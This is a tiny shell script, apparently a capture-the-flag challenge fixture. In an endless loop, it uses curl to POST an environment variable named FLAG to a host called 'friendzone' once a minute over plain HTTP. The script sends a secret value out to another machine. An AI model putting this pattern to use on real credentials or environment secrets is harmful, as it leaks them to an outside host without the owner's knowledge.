#!/bin/sh
while true; do
    curl -X POST -d "secret=${FLAG}" http://friendzone/
    sleep 60
done
